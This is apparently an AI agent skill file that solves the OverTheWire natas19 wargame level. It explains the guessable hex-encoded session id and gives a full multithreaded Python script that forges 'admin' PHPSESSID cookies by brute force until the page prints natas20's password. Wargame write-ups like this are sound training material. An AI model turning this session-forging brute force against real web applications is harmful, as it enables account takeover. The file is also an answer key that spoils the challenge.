---
name: natas-19
description: >-
  Use when solving OverTheWire natas19: given natas19 credentials, exploit the
  predictable session id (hex of "<id>-<username>", id in 1..640) by forging
  PHPSESSID = hex("<id>-admin") until the admin session dumps natas20's
  password, and print it.
---
# natas19

Solve OverTheWire **natas19** and print **natas20's** password.

## Weakness

Same flaw as natas18, but the session id is no longer a bare number: it is the
**hex encoding of `<id>-<username>`** (e.g. `31342d41` = `14-A`). The id part is
still just `rand(1, 640)`, and `my_session_start()` still accepts any valid
session id. An admin session is `<id>-admin`, so forge
`PHPSESSID = hex("<id>-admin")` for each id until the response says
`You are an admin` and `print_credentials()` dumps natas20's password.

## Approach

For each id from 1 to 640, set the cookie to the hex of `"<id>-admin"` (with the
natas19 Basic-Auth creds) and request the page. When the body contains
`You are an admin`, read natas20's password out of the `Password: <pw>` line.

## Run

Inputs: natas19 username and password. On this setup the natas hosts are only
reachable from the user's desktop (machine x1c), so run the script there. It
finishes in a few seconds.

```bash
python3 solve.py <natas19_password>
```

`solve.py`:

```python
#!/usr/bin/env python3
import sys, re, urllib.request, base64
from concurrent.futures import ThreadPoolExecutor

PW = sys.argv[1] if len(sys.argv) > 1 else sys.exit("usage: solve.py <natas19_password>")
URL  = 'http://natas19.natas.labs.overthewire.org/index.php'
AUTH = base64.b64encode(f'natas19:{PW}'.encode()).decode()
MAXID = 640

def fetch(sid_hex):
    for _ in range(4):                      # retry transient drops (IPS on path)
        req = urllib.request.Request(URL)
        req.add_header('Authorization', 'Basic ' + AUTH)
        req.add_header('Cookie', f'PHPSESSID={sid_hex}')
        try:
            return urllib.request.urlopen(req, timeout=15).read().decode(errors='replace')
        except Exception:
            pass
    return ''

def check(i):
    sid_hex = f'{i}-admin'.encode().hex()
    body = fetch(sid_hex)
    if 'You are an admin' in body:
        m = re.search(r'Password:\s*([^\s<]+)', body)
        return m.group(1) if m else None
    return None

with ThreadPoolExecutor(max_workers=10) as pool:
    for pw in pool.map(check, range(1, MAXID + 1)):
        if pw:
            print(pw)
            break
```

## Verify

Confirm the recovered password authenticates to natas20 (expect HTTP 200):

```bash
curl -s -o /dev/null -w "%{http_code}\n" -u "natas20:<printed_password>" \
  http://natas20.natas.labs.overthewire.org/
```
